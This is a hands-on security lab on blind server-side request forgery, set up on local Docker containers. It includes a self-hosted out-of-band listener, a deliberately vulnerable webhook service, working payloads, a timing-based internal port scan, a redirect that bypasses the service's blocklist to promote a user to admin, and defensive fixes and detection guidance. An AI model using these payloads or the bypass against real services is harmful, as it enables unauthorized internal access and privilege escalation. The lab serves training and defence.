# Lab: Blind SSRF with OOB

Prove and then exploit a server-side request forgery whose response body you never get to see, using an out-of-band listener you host yourself — no commercial collaborator, no public DNS name, no traffic leaving the machine.

> [!warning] Authorized use only
> Run this only against the disposable containers described below, on the isolated Docker network
> this lab creates. The out-of-band server answers **every** DNS query with an address you choose;
> never point a real resolver at it, never bind it to a public interface, and never use these
> techniques against infrastructure you do not own.

**Module:** Server-Side Attacks · **Target:** self-hosted Node containers on a private Docker network (`ssrf_target.js`, `internal_admin.js`, `oob.js`, written below) · **Difficulty:** Advanced · **Time:** ~85 min · **OWASP:** A10:2021

> [!important] Evidence provenance
> Every request, response, timing measurement and log line in this note was **captured on the
> authoring host**: Docker with the `node:22-bookworm` image, **Node v24.18.0** on the host,
> `curl 8.20.0`. Nothing is reconstructed. **Burp Collaborator is not available here** — Burp Suite
> is not installed — so the out-of-band channel is a fifty-line Node server, and the walkthrough is
> explicit about what that costs you compared with the commercial tool.

---

## Objective

By the end you will have taken a webhook-testing endpoint that answers `{"status":"queued"}` to
absolutely everything, and turned it into: a confirmed SSRF via an HTTP callback, a confirmed SSRF via
a **DNS query alone** when the HTTP connection is blocked, an internal port scan derived purely from
response timing, and finally a privilege escalation on an internal admin API that the vulnerable
service refuses to talk to — through a filter you bypass with a redirect.

The concrete artefact is the internal service's user list changing from
`{"id":2,"name":"wiener","role":"user"}` to `{"id":2,"name":"wiener","role":"admin"}` as a result of
one request you sent to a *different* service, with the internal service's own log showing the request
arriving from the vulnerable host.

---

## Prerequisites

Knowledge:

- [[Blind-SSRF]] — why a blind sink needs an out-of-band channel, and what "out-of-band" means.
- [[SSRF-Filter-Bypass]] — the filter-evasion families, of which redirect-following is one.
- [[Server-Side-Request-Forgery-(SSRF)-Payloads]] — the payload reference this lab draws from.
- Basic Docker networking: what a user-defined bridge is, and what `--dns` does to a container.

Tooling:

- `docker`, and the `node:22-bookworm` image (`docker pull node:22-bookworm`, ~1 GB). All three
  services are Node standard library only — no `npm install`, so nothing is downloaded at build time.
- `curl` and `python3` on the host.
- **Burp Suite and Burp Collaborator are not installed here.** Collaborator gives you a public
  hostname with authoritative DNS, HTTP and SMTP listeners, and per-payload correlation identifiers —
  see [[Burp-Collaborator]]. This lab reproduces the DNS and HTTP halves locally. What it cannot
  reproduce is *reachability from the public internet*, which is exactly the property you need when
  the vulnerable host is not yours; on a real engagement use Collaborator, `interactsh`, or a domain
  you control with a listener on it.

---

## Environment Setup

### 1. Network and ports

```bash
ss -tlnp | grep -E ':(5108|5109|5110)\b' || echo 'ports 5108, 5109 and 5110 are free'
mkdir -p ~/labs/awast && cd ~/labs/awast
docker network rm awast-net 2>/dev/null
docker network create --subnet 172.28.0.0/16 awast-net
```

Fixed addresses make every command in this lab copy-pasteable:

| Address | Container | Published to host | Role |
| --- | --- | --- | --- |
| 172.28.0.10 | `awast-oob` | `127.0.0.1:5110` → 80 | Your out-of-band listener: HTTP :80 and DNS :53 |
| 172.28.0.20 | `awast-internal` | **not published** | The "internal" admin API — unreachable from your host |
| 172.28.0.30 | `awast-ssrf` | `127.0.0.1:5108` → 8080 | The vulnerable webhook tester |
| 172.28.0.31 | `awast-ssrf-fixed` | `127.0.0.1:5109` → 8080 | The remediated build |

> [!note] "Internal" here means *the target's filter refuses it*, not *you cannot route to it*
> `awast-internal` publishes no host port, but on a **Linux** Docker host the bridge network is
> routable from the host anyway — `curl http://172.28.0.20:8080/admin/api/users` works directly, and
> the walkthrough uses that to verify state. Say this plainly rather than pretending otherwise: the
> boundary being crossed in step 6 is the vulnerable service's **destination blocklist**, and the
> evidence that it was crossed is the internal service's own log recording the request arriving from
> `172.28.0.30`. On Docker Desktop (macOS/Windows) the bridge is *not* host-routable, so use the
> `docker exec` form of every verification command there.

### 2. The out-of-band server

Save as `oob.js`. This is your Collaborator. It logs every HTTP request and every DNS query, answers
A records, and — on `/r/<host:port>/<path>` — issues a 302 to an internal URL, which is what makes the
filter bypass in step 6 possible.

```javascript
#!/usr/bin/env node
// Self-hosted out-of-band interaction server: HTTP on :80, DNS on :53/udp.
// A local stand-in for a commercial collaborator. Authorised lab use only.
const http = require('node:http');
const dgram = require('node:dgram');

const ANSWER_IP = process.env.ANSWER_IP || '172.28.0.10';
const ts = () => new Date().toISOString().slice(11, 23);

// ------------------------------------------------------------------ HTTP ---
http.createServer((req, res) => {
  console.log(`[${ts()}] HTTP  ${req.method} ${req.url}  from ${req.socket.remoteAddress}`);
  for (const h of ['host', 'user-agent', 'referer', 'authorization'])
    if (req.headers[h]) console.log(`           ${h}: ${req.headers[h]}`);
  // /r/<host:port>/<path> answers 302 to an internal URL — redirect filter bypass
  if (req.url.startsWith('/r/')) {
    const target = 'http://' + req.url.slice(3);
    console.log(`           -> 302 ${target}`);
    res.writeHead(302, { Location: target, 'Content-Length': '0' });
    return res.end();
  }
  res.writeHead(200, { 'Content-Type': 'text/plain' });
  res.end('oob-ok\n');
}).listen(80, '0.0.0.0', () => console.log(`[${ts()}] HTTP  listening on :80`));

// ------------------------------------------------------------------- DNS ---
const TYPES = { 1: 'A', 2: 'NS', 5: 'CNAME', 16: 'TXT', 28: 'AAAA', 33: 'SRV', 65: 'HTTPS' };
const sock = dgram.createSocket('udp4');
sock.on('message', (msg, rinfo) => {
  let off = 12, labels = [];
  while (msg[off] !== 0) { const n = msg[off]; labels.push(msg.slice(off + 1, off + 1 + n).toString('latin1')); off += 1 + n; }
  off += 1;
  const qtype = msg.readUInt16BE(off);
  const qname = labels.join('.');
  console.log(`[${ts()}] DNS   ${(TYPES[qtype] || qtype).padEnd(5)} ${qname}  from ${rinfo.address}`);
  const header = Buffer.alloc(12);
  msg.copy(header, 0, 0, 2);                       // transaction id
  header.writeUInt16BE(0x8180, 2);                 // response, recursion available
  header.writeUInt16BE(1, 4); header.writeUInt16BE(qtype === 1 ? 1 : 0, 6);
  const question = msg.slice(12, off + 4);
  if (qtype !== 1) return sock.send(Buffer.concat([header, question]), rinfo.port, rinfo.address);
  const rr = Buffer.alloc(16);
  rr.writeUInt16BE(0xc00c, 0); rr.writeUInt16BE(1, 2); rr.writeUInt16BE(1, 4);
  rr.writeUInt32BE(30, 6); rr.writeUInt16BE(4, 10);
  // Names beginning `dns-only` are answered with 127.0.0.1 so the follow-up
  // HTTP connection fails inside the victim, leaving DNS as the only channel.
  const ip = qname.startsWith('dns-only') ? '127.0.0.1' : ANSWER_IP;
  ip.split('.').forEach((o, i) => rr.writeUInt8(Number(o), 12 + i));
  sock.send(Buffer.concat([header, question, rr]), rinfo.port, rinfo.address);
});
sock.bind(53, '0.0.0.0', () => console.log(`[${ts()}] DNS   listening on :53/udp, answering A ${ANSWER_IP}`));
```

> [!note] Why the DNS server runs in a container
> Binding UDP/53 needs privilege on the host, and Docker's `--dns` flag takes an address but no port.
> Running the listener inside a container gives it its own IP and its own port 53 without touching
> the host's resolver at all. This is also why the lab needs a user-defined network: containers on
> the default bridge cannot be given fixed addresses.

### 3. The internal service

Save as `internal_admin.js`. Note the state-changing **GET** — no authentication, no CSRF token,
because "it is only reachable from inside the VPC".

```javascript
#!/usr/bin/env node
// "Internal" admin API — no authentication, never published to the host.
// Stands in for the kind of service that lives only on a private subnet.
const http = require('node:http');
let users = [ { id: 1, name: 'alice', role: 'admin' },
               { id: 2, name: 'wiener', role: 'user' } ];
const audit = [];
http.createServer((req, res) => {
  const u = new URL(req.url, 'http://internal');
  audit.push(`${new Date().toISOString()} ${req.method} ${req.url} from ${req.socket.remoteAddress}`);
  console.log(audit[audit.length - 1]);
  const json = (c, o) => { res.writeHead(c, { 'Content-Type': 'application/json' }); res.end(JSON.stringify(o)); };
  if (u.pathname === '/admin/api/users') return json(200, users);
  if (u.pathname === '/admin/api/audit') return json(200, audit);
  const m = u.pathname.match(/^\/admin\/api\/users\/(\d+)\/promote$/);
  if (m) {                                   // a state-changing GET: no CSRF token, no auth
    const user = users.find(x => x.id === Number(m[1]));
    if (!user) return json(404, { error: 'no such user' });
    user.role = 'admin';
    return json(200, { status: 'promoted', user });
  }
  if (u.pathname === '/') return json(200, { service: 'acme-internal-admin', version: '1.4.0' });
  json(404, { error: 'not found' });
}).listen(8080, '0.0.0.0', () => console.log('internal admin API on :8080'));
```

### 4. The vulnerable service

Save as `ssrf_target.js`. Two endpoints with the same sink: one unfiltered, one behind the kind of
host blocklist that appears in real code.

```javascript
#!/usr/bin/env node
// Deliberately vulnerable webhook tester. Authorised lab use only.
// The response body of the fetch is NEVER returned to the caller — this is a
// *blind* SSRF, which is what makes an out-of-band channel necessary.
const http = require('node:http');

// A naive, string-matching blocklist — the kind that appears in real code.
const BLOCKED = [/^127\./, /^10\./, /^192\.168\./, /^172\.(1[6-9]|2[0-9]|3[01])\./,
                 /^169\.254\./, /localhost/i, /\bmetadata\b/i];

const send = (res, code, obj) => {
  res.writeHead(code, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(obj));
};
const readBody = (req) => new Promise(r => { let b = '';
  req.on('data', c => b += c); req.on('end', () => { try { r(JSON.parse(b || '{}')); } catch { r({}); } }); });

http.createServer(async (req, res) => {
  const u = new URL(req.url, 'http://target');

  // ---- endpoint 1: no filter at all -------------------------------------
  if (u.pathname === '/webhook/test' && req.method === 'POST') {
    const b = await readBody(req);
    const t0 = Date.now();
    try {
      await fetch(b.url, { redirect: 'follow', signal: AbortSignal.timeout(5000) });
    } catch (e) { /* swallowed: the caller learns nothing */ }
    return send(res, 202, { status: 'queued', ms: Date.now() - t0 });
  }

  // ---- endpoint 2: the same sink behind a host blocklist -----------------
  if (u.pathname === '/webhook/test-filtered' && req.method === 'POST') {
    const b = await readBody(req);
    let host;
    try { host = new URL(b.url).hostname; } catch { return send(res, 400, { error: 'bad url' }); }
    if (BLOCKED.some(re => re.test(host)))
      return send(res, 400, { error: 'destination not allowed', host });
    const t0 = Date.now();
    try {
      await fetch(b.url, { redirect: 'follow', signal: AbortSignal.timeout(5000) });
    } catch (e) { /* swallowed */ }
    return send(res, 202, { status: 'queued', host, ms: Date.now() - t0 });
  }

  send(res, 404, { error: 'not found' });
}).listen(8080, '0.0.0.0', () => console.log('webhook tester on :8080'));
```

### 5. Start the range

```bash
for c in awast-oob awast-internal awast-ssrf; do docker rm -f $c 2>/dev/null; done
docker run -d --name awast-oob --network awast-net --ip 172.28.0.10 \
  -p 127.0.0.1:5110:80 -v "$PWD/oob.js:/app/oob.js:ro" -w /app \
  node:22-bookworm node oob.js
docker run -d --name awast-internal --network awast-net --ip 172.28.0.20 \
  -v "$PWD/internal_admin.js:/app/internal_admin.js:ro" -w /app \
  node:22-bookworm node internal_admin.js
docker run -d --name awast-ssrf --network awast-net --ip 172.28.0.30 --dns 172.28.0.10 \
  -p 127.0.0.1:5108:8080 -v "$PWD/ssrf_target.js:/app/ssrf_target.js:ro" -w /app \
  node:22-bookworm node ssrf_target.js
sleep 4
docker logs awast-oob | tail -2
curl -s -X POST http://127.0.0.1:5108/webhook/test -H 'Content-Type: application/json' \
  -d '{"url":"http://172.28.0.10/boot-check"}'; echo
docker logs awast-oob | tail -3
```

```text
[15:32:06.013] DNS   listening on :53/udp, answering A 172.28.0.10
[15:32:06.020] HTTP  listening on :80
{"status":"queued","ms":8}
[15:32:10.335] HTTP  GET /boot-check  from 172.28.0.30
           host: 172.28.0.10
           user-agent: node
```

Confirm the internal service is up, and note the state you will be changing later:

```bash
curl -s http://172.28.0.20:8080/admin/api/users; echo
```

```text
[{"id":1,"name":"alice","role":"admin"},{"id":2,"name":"wiener","role":"user"}]
```

If that fails on your platform (see the note above), use
`docker exec awast-oob curl -s http://172.28.0.20:8080/admin/api/users` instead — every verification
step in this lab has both forms.

---

## Walkthrough

A shorthand for the rest:

```bash
J='Content-Type: application/json'; T=http://127.0.0.1:5108
hit(){ curl -s -X POST "$T$1" -H "$J" -d "{\"url\":\"$2\"}"; echo; }
```

### 1. Establish that the endpoint is blind

Send four wildly different URLs and compare the responses:

```bash
hit /webhook/test 'http://webhook.acme.example/hook'
hit /webhook/test 'http://172.28.0.10/legit'
hit /webhook/test 'http://probe-a1b2c3.oob.lab/confirm'
hit /webhook/test 'http://dns-only-9f8e7d.oob.lab/never-reached'
```

```text
{"status":"queued","ms":8}
{"status":"queued","ms":3}
{"status":"queued","ms":2}
{"status":"queued","ms":2}
```

A non-existent host, a host that answers, a host that 200s, a host whose connection is refused — one
response for all four. **No amount of reading the response will ever tell you whether this endpoint
fetches anything.** That is the definition of blind, and it is why testers walk past these endpoints.

### 2. Confirm the SSRF out-of-band, over HTTP

```bash
docker logs awast-oob | tail -12
```

```text
[15:32:47.726] DNS   A     webhook.acme.example  from 172.28.0.30
[15:32:47.729] HTTP  GET /hook  from 172.28.0.30
           host: webhook.acme.example
           user-agent: node
[15:32:47.739] HTTP  GET /legit  from 172.28.0.30
           host: 172.28.0.10
           user-agent: node
[15:32:47.750] DNS   A     probe-a1b2c3.oob.lab  from 172.28.0.30
[15:32:47.750] HTTP  GET /confirm  from 172.28.0.30
           host: probe-a1b2c3.oob.lab
           user-agent: node
[15:32:47.759] DNS   A     dns-only-9f8e7d.oob.lab  from 172.28.0.30
```

That is the finding. `172.28.0.30` is the vulnerable service, and it made every one of those requests
on your behalf. Note the `user-agent: node` — the fetch library fingerprints the backend, which is
worth recording: it tells you which URL parser and which redirect semantics you are up against.

Use a unique, high-entropy label per payload (`probe-a1b2c3`) exactly as Collaborator does. When a
callback arrives hours later from an unrelated address, that label is the only thing that tells you
which parameter caused it — asynchronous, delayed and third-party-triggered callbacks are common, and
an unlabelled probe is unattributable.

### 3. Confirm it with DNS alone

Look again at the last line of step 2. The `dns-only-9f8e7d.oob.lab` payload produced a **DNS query
and no HTTP request**, because the server answered that name with `127.0.0.1` and nothing was
listening on port 80 inside the victim's own container. The connection failed; the lookup still
happened.

This is the single most important technique in blind SSRF testing. Egress filtering commonly blocks
outbound HTTP while leaving DNS resolution working, because the host still has to resolve names to
function. A DNS interaction therefore proves the sink even when no HTTP callback ever arrives — and
it is also the reason a payload should always use a **hostname**, never a bare IP: an IP payload
produces no DNS query, and you lose the more resilient of the two channels.

Chained DNS lookups are the general form: `A`, `AAAA`, `HTTPS` and `SRV` queries, and any resolver in
the path, all leave a record. The `TYPES` table in `oob.js` prints the query type so you can see which
one the backend actually asked for.

### 4. Map the internal network by timing

The endpoint returns the elapsed milliseconds, which is unusually generous — but even without it you
would measure the round trip with `curl -w '%{time_total}'`. Three probes each, against an internal
host that exists, an address on the subnet that does not, and addresses that are off-net entirely:

```bash
printf '%-40s %s\n' 'URL' 'ms'
for u in http://172.28.0.20:8080/ http://172.28.0.20:8081/ http://172.28.0.20:22/ \
         http://172.28.0.99:8080/ http://10.99.99.99:8080/ http://169.254.169.254/latest/meta-data/; do
  for i in 1 2 3; do
    ms=$(curl -s -X POST "$T/webhook/test" -H "$J" -d "{\"url\":\"$u\"}" \
         | python3 -c 'import sys,json;print(json.load(sys.stdin)["ms"])')
    printf '%-40s %s\n' "$u" "$ms"
  done
done
```

```text
URL                                      ms
http://172.28.0.20:8080/                 5
http://172.28.0.20:8080/                 2
http://172.28.0.20:8080/                 2
http://172.28.0.20:8081/                 1
http://172.28.0.20:8081/                 1
http://172.28.0.20:8081/                 1
http://172.28.0.20:22/                   1
http://172.28.0.20:22/                   0
http://172.28.0.20:22/                   0
http://172.28.0.99:8080/                 3058
http://172.28.0.99:8080/                 3060
http://172.28.0.99:8080/                 3065
http://10.99.99.99:8080/                 5000
http://10.99.99.99:8080/                 5001
http://10.99.99.99:8080/                 5001
http://169.254.169.254/latest/meta-data/ 5000
http://169.254.169.254/latest/meta-data/ 5000
http://169.254.169.254/latest/meta-data/ 5000
```

Three distinct populations, and each one means something different:

| Timing | What happened | Inference |
| --- | --- | --- |
| **0–1 ms** | TCP RST returned immediately | Host is up; **port is closed** |
| **2–5 ms** | Connection established, response read | Host is up; **port is open** |
| **~3060 ms** | No ARP reply on the local subnet | **No host at that address** on a directly attached network |
| **5000 ms** | The client's own timeout expired | Address is **off-net or silently filtered** — no ICMP, no RST |

Open versus closed is only a few milliseconds apart here, so take at least three samples and compare
medians; on a real target with real latency the gap widens. The unambiguous split — responds at all
versus times out — is what maps the reachable network, and it is enough to enumerate a /24 and find
the one host that answers.

Note also that `169.254.169.254` timed out: this container has no cloud metadata service, and a
five-second timeout is exactly what "not present" looks like. Do not report a metadata finding on the
strength of a timeout. See [[SSRF-to-Cloud-Metadata]] for what a real hit looks like.

### 5. Meet the filter

The second endpoint applies a host blocklist:

```bash
curl -s -X POST "$T/webhook/test-filtered" -H "$J" -d '{"url":"http://172.28.0.20:8080/admin/api/users"}'; echo
curl -s -X POST "$T/webhook/test-filtered" -H "$J" -d '{"url":"http://127.0.0.1:8080/"}'; echo
curl -s -X POST "$T/webhook/test-filtered" -H "$J" -d '{"url":"http://169.254.169.254/latest/meta-data/"}'; echo
```

```text
{"error":"destination not allowed","host":"172.28.0.20"}
{"error":"destination not allowed","host":"127.0.0.1"}
{"error":"destination not allowed","host":"169.254.169.254"}
```

The blocklist works — against the literal strings it knows about. It is also the last line of defence
the developer wrote.

### 6. Bypass the filter with a redirect

The filter inspects the **submitted** URL. The `fetch()` call underneath uses `redirect: 'follow'`,
and the hop it follows is never re-validated. So submit a URL the filter likes, on a host you control,
and let that host redirect the fetch wherever you want.

First, capture the internal state:

```bash
docker exec awast-oob curl -s http://172.28.0.20:8080/admin/api/users; echo
```

```text
[{"id":1,"name":"alice","role":"admin"},{"id":2,"name":"wiener","role":"user"}]
```

Then fire the chained payload. `redir-9c2f.oob.lab` is not in the blocklist, resolves to your OOB
server, and your OOB server answers `302 Location: http://172.28.0.20:8080/…`:

```http
POST /webhook/test-filtered HTTP/1.1
Host: 127.0.0.1:5108
Content-Type: application/json

{"url":"http://redir-9c2f.oob.lab/r/172.28.0.20:8080/admin/api/users/2/promote"}
```

```bash
curl -s -X POST "$T/webhook/test-filtered" -H "$J" \
  -d '{"url":"http://redir-9c2f.oob.lab/r/172.28.0.20:8080/admin/api/users/2/promote"}'; echo
docker exec awast-oob curl -s http://172.28.0.20:8080/admin/api/users; echo
```

```text
{"status":"queued","host":"redir-9c2f.oob.lab","ms":4}
[{"id":1,"name":"alice","role":"admin"},{"id":2,"name":"wiener","role":"admin"}]
```

`wiener` is now an admin. Both sides of the chain are in the logs:

```text
--- awast-oob ---
[15:33:50.974] DNS   A     redir-9c2f.oob.lab  from 172.28.0.30
[15:33:50.975] HTTP  GET /r/172.28.0.20:8080/admin/api/users/2/promote  from 172.28.0.30
           host: redir-9c2f.oob.lab
           user-agent: node
           -> 302 http://172.28.0.20:8080/admin/api/users/2/promote

--- awast-internal ---
2026-08-20T15:33:50.976Z GET /admin/api/users/2/promote from 172.28.0.30
```

The internal service saw the request arrive from `172.28.0.30` — the vulnerable application — one
millisecond after the redirect was issued.

### 7. What blind SSRF can and cannot do

Be precise about this in a report, because it is where findings get over- and under-rated:

| Capability | Available blind? | Why |
| --- | --- | --- |
| Prove the sink exists | **Yes** | HTTP or DNS callback. |
| Map internal hosts and ports | **Yes** | Timing oracle, as in step 4. |
| Trigger a state change internally | **Yes** | Step 6 — any GET with a side effect. |
| Reach a filtered address | **Yes** | Redirect, DNS rebinding, alternate IP encodings, or a hostname that resolves inward. |
| **Read** an internal response body | **No, not directly** | The body is discarded. You need a second bug — an error message that echoes the response, a stored preview, an XXE, or a parser that turns the body into a new request. |

That last row is what separates blind SSRF from full SSRF. Do not claim data exfiltration you have not
demonstrated; claim the escalation you *did* demonstrate, which here is unauthenticated privilege
change on an internal service. [[Protocol-Smuggling-via-SSRF]] and [[Routing-Based-SSRF]] cover the
routes that upgrade blind to full.

---

## Expected Result

> [!success] Proof of exploitation
> A webhook endpoint that answered `{"status":"queued"}` to every input was proven to fetch
> attacker-supplied URLs by an HTTP callback (`GET /confirm from 172.28.0.30`) and, independently, by
> a DNS query alone (`DNS A dns-only-9f8e7d.oob.lab from 172.28.0.30`) when the follow-up connection
> was made to fail. Response timing separated open ports (2–5 ms) from closed ports (0–1 ms), absent
> hosts (~3060 ms) and off-net addresses (5000 ms). The filtered endpoint rejected
> `http://172.28.0.20:8080/…` outright, but accepted
> `http://redir-9c2f.oob.lab/r/172.28.0.20:8080/admin/api/users/2/promote`, whose 302 was followed
> without re-validation — changing the internal service's user record from
> `{"id":2,"name":"wiener","role":"user"}` to `{"id":2,"name":"wiener","role":"admin"}`, with the
> internal service logging `GET /admin/api/users/2/promote from 172.28.0.30`.

---

## Detection

| Source | Signal |
| --- | --- |
| Egress DNS logs | Resolution of names your organisation does not own, from application servers that have no business resolving arbitrary names. This is the highest-value SSRF telemetry that exists, because it fires even when the HTTP connection is blocked — the `dns-only` payload in step 3 left a DNS record and nothing else. |
| Egress proxy / firewall | Outbound connections from an application tier to arbitrary internet hosts. A backend that legitimately calls three partner APIs should not be reaching a new hostname every hour. |
| Application log | The submitted URL, if it is logged. Log it — a webhook tester that does not record the destination is undebuggable as well as undetectable. |
| Internal service logs | Requests from an application-tier source address to an admin path. In the capture above, `awast-internal` logged `GET /admin/api/users/2/promote from 172.28.0.30` — a promotion request from a machine that has no reason to issue one. |
| Internal service logs | `User-Agent: node`, `python-requests`, `Go-http-client`, `curl` — server-side HTTP clients arriving where only browsers should. |
| Redirect telemetry | An outbound request that receives a 3xx to an RFC 1918 address. That combination has almost no legitimate use and is a near-perfect SSRF signature. |
| Timing | Bursts of short-lived outbound connections to sequential ports on one internal address — the step-4 scan. |

What a defender would **not** see:

- Anything in the application's HTTP responses. Every request in this lab returned `202` with a
  fixed body; response-based anomaly detection is blind to blind SSRF, by construction.
- The internal *response*. The vulnerable service discards it, so even a full packet capture of the
  application's outbound traffic will not show an operator what the attacker learned — only what was
  requested.
- The DNS query, if the application resolves through a local caching resolver that does not log, or
  if the second lookup is served from cache. Log at the recursive resolver, and log cache misses and
  hits differently.

---

## Remediation

Save as `ssrf_fixed.js` and run it as `awast-ssrf-fixed` on 172.28.0.31 / `127.0.0.1:5109`:

```javascript
#!/usr/bin/env node
// Fixed webhook tester: destination allow-list, resolve-then-check-then-connect,
// redirects rejected rather than followed. Authorised lab use only.
const http = require('node:http');
const dns  = require('node:dns').promises;
const net  = require('node:net');

const ALLOWED_HOSTS = new Set(['hooks.acme-partner.example', 'webhook.site']);

function isPrivate(ip) {
  if (net.isIPv4(ip)) {
    const [a, b] = ip.split('.').map(Number);
    return a === 0 || a === 10 || a === 127 ||
           (a === 172 && b >= 16 && b <= 31) ||
           (a === 192 && b === 168) || (a === 169 && b === 254) ||
           (a === 100 && b >= 64 && b <= 127) || a >= 224;
  }
  return true;                                   // reject IPv6 outright here
}

const send = (res, c, o) => { res.writeHead(c, { 'Content-Type': 'application/json' }); res.end(JSON.stringify(o)); };
const readBody = (req) => new Promise(r => { let b = '';
  req.on('data', c => b += c); req.on('end', () => { try { r(JSON.parse(b || '{}')); } catch { r({}); } }); });

http.createServer(async (req, res) => {
  if (new URL(req.url, 'http://t').pathname !== '/webhook/test' || req.method !== 'POST')
    return send(res, 404, { error: 'not found' });
  const b = await readBody(req);
  let url;
  try { url = new URL(b.url); } catch { return send(res, 400, { error: 'bad url' }); }
  if (url.protocol !== 'https:' && url.protocol !== 'http:')
    return send(res, 400, { error: 'scheme not allowed', scheme: url.protocol });
  if (!ALLOWED_HOSTS.has(url.hostname))
    return send(res, 400, { error: 'destination not on the allow-list', host: url.hostname });
  let addrs;
  try { addrs = await dns.resolve4(url.hostname); }
  catch { return send(res, 400, { error: 'destination does not resolve' }); }
  const bad = addrs.filter(isPrivate);
  if (bad.length) return send(res, 400, { error: 'destination resolves to a private address', addrs });
  try {
    // redirect: 'manual' — a 3xx is a failure, not a hop to re-validate.
    const r = await fetch(url, { redirect: 'manual', signal: AbortSignal.timeout(5000) });
    if (r.status >= 300 && r.status < 400)
      return send(res, 400, { error: 'destination redirected; refusing to follow',
                              location: r.headers.get('location') });
    return send(res, 202, { status: 'queued', code: r.status });
  } catch { return send(res, 502, { error: 'destination unreachable' }); }
}).listen(8080, '0.0.0.0', () => console.log('fixed webhook tester on :8080'));
```

```bash
docker run -d --name awast-ssrf-fixed --network awast-net --ip 172.28.0.31 --dns 172.28.0.10 \
  -p 127.0.0.1:5109:8080 -v "$PWD/ssrf_fixed.js:/app/ssrf_fixed.js:ro" -w /app \
  node:22-bookworm node ssrf_fixed.js
sleep 3
F=http://127.0.0.1:5109/webhook/test
for u in 'http://172.28.0.20:8080/admin/api/users' \
         'http://redir-9c2f.oob.lab/r/172.28.0.20:8080/admin/api/users/2/promote' \
         'file:///etc/passwd' \
         'http://hooks.acme-partner.example/hook'; do
  printf '%-64s -> ' "$u"; curl -s -X POST "$F" -H "$J" -d "{\"url\":\"$u\"}"; echo
done
```

```text
http://172.28.0.20:8080/admin/api/users                          -> {"error":"destination not on the allow-list","host":"172.28.0.20"}
http://redir-9c2f.oob.lab/r/172.28.0.20:8080/admin/api/users/2/promote -> {"error":"destination not on the allow-list","host":"redir-9c2f.oob.lab"}
file:///etc/passwd                                               -> {"error":"scheme not allowed","scheme":"file:"}
http://hooks.acme-partner.example/hook                           -> {"error":"destination resolves to a private address","addrs":["172.28.0.10"]}
```

The last line is the most instructive. `hooks.acme-partner.example` **is** on the allow-list — but in
this lab's DNS it resolves to `172.28.0.10`, a private address, and the resolve-then-check step caught
it. That is the DNS-rebinding defence firing, verified live rather than asserted.

Controls in priority order:

1. **Allow-list destinations.** A finite set of hostnames the feature is supposed to reach. Every
   other control on this list is compensating for not having this one.
2. **Resolve first, validate the resolved addresses, then connect to the address you validated.**
   Checking a hostname and then handing the *hostname* to the HTTP client leaves a window in which
   DNS can answer differently — that is DNS rebinding. Pin the connection to the checked IP.
3. **Do not follow redirects** (`redirect: 'manual'`), or re-run the full validation on every hop. In
   this lab the entire filter bypass came down to one option value.
4. **Restrict the scheme** to `http`/`https`; reject `file:`, `gopher:`, `dict:`, `ftp:` and the rest.
   See [[Protocol-Smuggling-via-SSRF]] for what the others buy an attacker.
5. **Deny link-local, loopback, RFC 1918, CGNAT, multicast and IPv6** — including
   IPv4-mapped IPv6 (`::ffff:169.254.169.254`) and every alternate encoding of them. Use a vetted
   library rather than hand-rolled regexes; the `isPrivate` function above is deliberately small and
   would need extending for production.
6. **Make the network do the work.** Deny egress from application tiers by default, force outbound
   traffic through a proxy that enforces the allow-list, and put internal admin APIs behind
   authentication anyway — the internal service in this lab was exploitable because it trusted the
   network, and defence in depth means it should not have.
7. **Log the destination and alert on unresolvable, private or newly seen hosts.**

The tempting-but-wrong fix is the blocklist you just bypassed. String-matching a URL cannot keep up
with `0177.0.0.1`, `2130706433`, `[::ffff:127.0.0.1]`, `127.1`, a hostname that resolves to
`127.0.0.1`, a redirect, or a URL parser that disagrees with your regex about where the host ends
(`http://expected.com@evil.example/`). Every one of those has broken a production blocklist.

---

## Cleanup

```bash
docker rm -f awast-oob awast-internal awast-ssrf awast-ssrf-fixed
docker network rm awast-net
rm -f ~/labs/awast/oob.js ~/labs/awast/internal_admin.js ~/labs/awast/ssrf_target.js ~/labs/awast/ssrf_fixed.js
```

Removing the network matters: a stray `172.28.0.0/16` bridge can collide with a VPN route later. Check
with `docker network ls` and `ip route` afterwards. Nothing is written outside Docker and the lab
directory, and the OOB server keeps no state on disk.

---

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `Error response from daemon: Pool overlaps with other one` | `172.28.0.0/16` collides with an existing network or a VPN route | Pick another subnet and update every address in the lab consistently |
| No DNS lines in `docker logs awast-oob` | The target container was started without `--dns 172.28.0.10` | `docker rm -f awast-ssrf` and re-run the `docker run` exactly as written |
| The `dns-only` payload also produces an HTTP line | You changed `ANSWER_IP`, or the name does not start with `dns-only` | Keep the prefix; the answer selection is literally `qname.startsWith('dns-only')` |
| Every timing is 5000 ms | The whole Docker network is down, or the target cannot route at all | `docker exec awast-ssrf getent hosts 172.28.0.20`, then check `docker network inspect awast-net` |
| Open and closed ports time the same | Loopback timings are noisy; you took one sample | Take five, compare medians, and prefer the responds-versus-timeout split |
| The redirect payload returns `destination not allowed` | Your redirect hostname matched a blocklist entry — for example anything containing `metadata` | Rename the label; `redir-<random>.oob.lab` is safe against this blocklist |
| `docker exec awast-oob curl` fails | `curl` is absent from the image variant you pulled | Use `docker exec awast-oob node -e "fetch('http://172.28.0.20:8080/admin/api/users').then(r=>r.text()).then(console.log)"` |

---

## References

- **CWE-918**, *Server-Side Request Forgery (SSRF)*. <https://cwe.mitre.org/data/definitions/918.html>
- OWASP *Server Side Request Forgery Prevention Cheat Sheet* — the allow-list and resolve-then-connect guidance used in the fix. <https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html>
- OWASP Web Security Testing Guide, *Testing for Server-Side Request Forgery* (WSTG-INPV-19). <https://owasp.org/www-project-web-security-testing-guide/>
- OWASP Top 10:2021, **A10:2021 – Server-Side Request Forgery**. <https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_%28SSRF%29/>
- MDN, `fetch()` `redirect` option — `follow` / `error` / `manual`. <https://developer.mozilla.org/en-US/docs/Web/API/RequestInit#redirect>
- Docker documentation, *DNS services for containers* — what `--dns` changes and what it does not. <https://docs.docker.com/engine/network/#dns-services>
- IETF **RFC 1918**, *Address Allocation for Private Internets*, and **RFC 3927**, *Dynamic Configuration of IPv4 Link-Local Addresses* — the ranges the fix denies. <https://www.rfc-editor.org/rfc/rfc1918>

---

## Related

- [[Blind-SSRF]] — the technique note: every out-of-band channel, and the delayed and second-order variants this lab does not build.
- [[SSRF-Filter-Bypass]] — the full bypass catalogue, including the IP encodings and parser differentials the redirect trick sits alongside.
